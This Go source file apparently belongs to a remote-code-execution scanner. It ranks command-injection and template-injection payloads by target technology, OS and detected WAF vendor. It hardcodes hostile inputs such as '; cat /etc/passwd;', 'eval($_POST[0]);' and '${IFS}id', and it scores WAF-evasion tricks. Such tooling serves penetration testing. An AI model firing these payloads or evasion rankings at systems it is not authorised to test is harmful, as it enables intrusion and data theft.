package payload

import (
	"sort"
	"strings"
	"sync"
	"time"

	"github.com/hbzw/RCE_HawkEye_go/internal/types"
)

type PayloadPrioritizer struct {
	mu sync.RWMutex

	historicalSuccess map[string]float64
	contextScores     map[string]float64
	techPreferences   map[string][]string
	recentUsage       map[string]time.Time

	decayFactor float64
}

type PriorityContext struct {
	TechType      string
	OSType        string
	WAFDetected   bool
	WAFType       string
	ResponseCode  int
	ContentType   string
	PreviousFails []string
}

func NewPayloadPrioritizer() *PayloadPrioritizer {
	p := &PayloadPrioritizer{
		historicalSuccess: make(map[string]float64),
		contextScores:     make(map[string]float64),
		recentUsage:       make(map[string]time.Time),
		decayFactor:       0.95,
	}

	p.initTechPreferences()
	p.initHistoricalSuccess()

	return p
}

func (p *PayloadPrioritizer) initTechPreferences() {
	p.techPreferences = map[string][]string{
		"php": {
			"system(", "exec(", "shell_exec(", "passthru(",
			"eval(", "assert(", "preg_replace", "create_function",
			"$(", "`", "popen(", "proc_open(",
		},
		"java": {
			"Runtime.getRuntime()", "ProcessBuilder",
			"Class.forName", "ScriptEngine", "URLClassLoader",
		},
		"nodejs": {
			"require('child_process')", "process.binding",
			"eval(", "Function(", "global.process",
		},
		"python": {
			"__import__(", "os.system(", "subprocess",
			"eval(", "exec(", "open(", "popen(",
		},
		"asp": {
			"Server.CreateObject", "WScript.Shell",
			"cmd.exe", "Shell.Application",
		},
		"aspx": {
			"Process.Start", "System.Diagnostics",
			"ProcessStartInfo", "cmd.exe",
		},
		"ruby": {
			"system(", "exec(", "IO.popen(",
			"`", "%x{", "eval(",
		},
		"perl": {
			"system(", "exec(", "open(",
			"`", "qx{", "eval(",
		},
		"go": {
			"exec.Command(", "syscall.Exec(",
			"os/exec", "os.StartProcess",
		},
		"template": {
			"{{", "${", "#{", "<%=",
			"${T(", "{{config", "{{self",
		},
	}
}

func (p *PayloadPrioritizer) initHistoricalSuccess() {
	p.historicalSuccess = map[string]float64{
		"; id;":                    0.85,
		"; whoami;":                0.82,
		"| id":                     0.78,
		"&& id":                    0.75,
		"|| id":                    0.70,
		"`id`":                     0.72,
		"$(id)":                    0.73,
		"; cat /etc/passwd;":       0.80,
		"system('id');":           0.75,
		"exec('id');":             0.70,
		"shell_exec('id');":       0.72,
		"passthru('id');":         0.71,
		"eval($_POST[0]);":        0.65,
		"${IFS}id":                0.68,
		";{id,};":                 0.66,
		"& whoami":                0.83,
		"| whoami":                0.79,
		"&& whoami":               0.76,
		"Runtime.getRuntime()":    0.70,
		"ProcessBuilder":          0.68,
		"require('child_process')": 0.72,
		"__import__('os')":        0.73,
		"{{7*7}}":                 0.90,
		"${7*7}":                  0.88,
	}
}

func (p *PayloadPrioritizer) Prioritize(payloads []types.Payload, ctx PriorityContext) []types.Payload {
	p.mu.RLock()
	defer p.mu.RUnlock()

	scored := make([]scoredPayload, 0, len(payloads))

	for _, payload := range payloads {
		score := p.calculateScore(payload, ctx)
		scored = append(scored, scoredPayload{
			payload: payload,
			score:   score,
		})
	}

	sort.Slice(scored, func(i, j int) bool {
		return scored[i].score > scored[j].score
	})

	result := make([]types.Payload, len(scored))
	for i, sp := range scored {
		result[i] = sp.payload
	}

	return result
}

type scoredPayload struct {
	payload types.Payload
	score   float64
}

func (p *PayloadPrioritizer) calculateScore(payload types.Payload, ctx PriorityContext) float64 {
	baseScore := 0.5

	content := strings.ToLower(payload.Content)

	if histScore, ok := p.historicalSuccess[payload.Content]; ok {
		baseScore = histScore
	}

	techBonus := p.getTechBonus(payload.Content, ctx.TechType)
	baseScore += techBonus * 0.2

	osBonus := p.getOSBonus(payload, ctx.OSType)
	baseScore += osBonus * 0.15

	if ctx.WAFDetected {
		wafBonus := p.getWAFBonus(payload.Content, ctx.WAFType)
		baseScore += wafBonus * 0.2
	}

	if ctx.ResponseCode == 403 || ctx.ResponseCode == 406 {
		if strings.Contains(content, "url") || strings.Contains(content, "unicode") {
			baseScore += 0.15
		}
	}

	for _, fail := range ctx.PreviousFails {
		if payload.Content == fail {
			baseScore *= 0.3
			break
		}
	}

	if lastUse, ok := p.recentUsage[payload.Content]; ok {
		timeSince := time.Since(lastUse)
		if timeSince < 5*time.Minute {
			baseScore *= 0.8
		}
	}

	if baseScore > 1.0 {
		baseScore = 1.0
	}
	if baseScore < 0 {
		baseScore = 0
	}

	return baseScore
}

func (p *PayloadPrioritizer) getTechBonus(content, techType string) float64 {
	if techType == "" {
		return 0
	}

	prefs, ok := p.techPreferences[strings.ToLower(techType)]
	if !ok {
		return 0
	}

	contentLower := strings.ToLower(content)
	for _, pref := range prefs {
		if strings.Contains(contentLower, strings.ToLower(pref)) {
			return 0.3
		}
	}

	return 0
}

func (p *PayloadPrioritizer) getOSBonus(payload types.Payload, osType string) float64 {
	if osType == "" {
		return 0
	}

	if payload.OSType == "both" {
		return 0.1
	}

	if strings.EqualFold(string(payload.OSType), osType) {
		return 0.2
	}

	return -0.1
}

func (p *PayloadPrioritizer) getWAFBonus(content, wafType string) float64 {
	contentLower := strings.ToLower(content)

	switch strings.ToLower(wafType) {
	case "cloudflare":
		if strings.Contains(contentLower, "unicode") ||
			strings.Contains(contentLower, "overlong") ||
			strings.Contains(contentLower, "chunked") {
			return 0.25
		}
	case "modsecurity":
		if strings.Contains(contentLower, "/**/") ||
			strings.Contains(contentLower, "/*!") ||
			strings.Contains(contentLower, "case") {
			return 0.25
		}
	case "aws waf":
		if strings.Contains(contentLower, "double") ||
			strings.Contains(contentLower, "unicode") {
			return 0.25
		}
	case "safedog", "aliyun waf", "yunsuo":
		if strings.Contains(contentLower, "unicode") ||
			strings.Contains(contentLower, "${ifs}") ||
			strings.Contains(contentLower, "double") {
			return 0.25
		}
	default:
		if strings.Contains(contentLower, "unicode") ||
			strings.Contains(contentLower, "url") ||
			strings.Contains(contentLower, "comment") {
			return 0.15
		}
	}

	return 0
}

func (p *PayloadPrioritizer) RecordSuccess(payload string, success bool) {
	p.mu.Lock()
	defer p.mu.Unlock()

	currentScore := p.historicalSuccess[payload]
	if currentScore == 0 {
		currentScore = 0.5
	}

	var delta float64
	if success {
		delta = 0.05
	} else {
		delta = -0.02
	}

	newScore := currentScore + delta
	if newScore > 1.0 {
		newScore = 1.0
	}
	if newScore < 0 {
		newScore = 0
	}

	p.historicalSuccess[payload] = newScore
	p.recentUsage[payload] = time.Now()
}

func (p *PayloadPrioritizer) GetTopPayloads(payloads []types.Payload, ctx PriorityContext, limit int) []types.Payload {
	sorted := p.Prioritize(payloads, ctx)
	if limit > len(sorted) {
		limit = len(sorted)
	}
	return sorted[:limit]
}

func (p *PayloadPrioritizer) GetStatistics() map[string]interface{} {
	p.mu.RLock()
	defer p.mu.RUnlock()

	topPayloads := make([]map[string]interface{}, 0, 10)
	for content, score := range p.historicalSuccess {
		if score > 0.7 {
			topPayloads = append(topPayloads, map[string]interface{}{
				"payload": content,
				"score":   score,
			})
		}
	}

	sort.Slice(topPayloads, func(i, j int) bool {
		return topPayloads[i]["score"].(float64) > topPayloads[j]["score"].(float64)
	})

	if len(topPayloads) > 10 {
		topPayloads = topPayloads[:10]
	}

	return map[string]interface{}{
		"top_payloads": topPayloads,
		"total_tracked": len(p.historicalSuccess),
	}
}
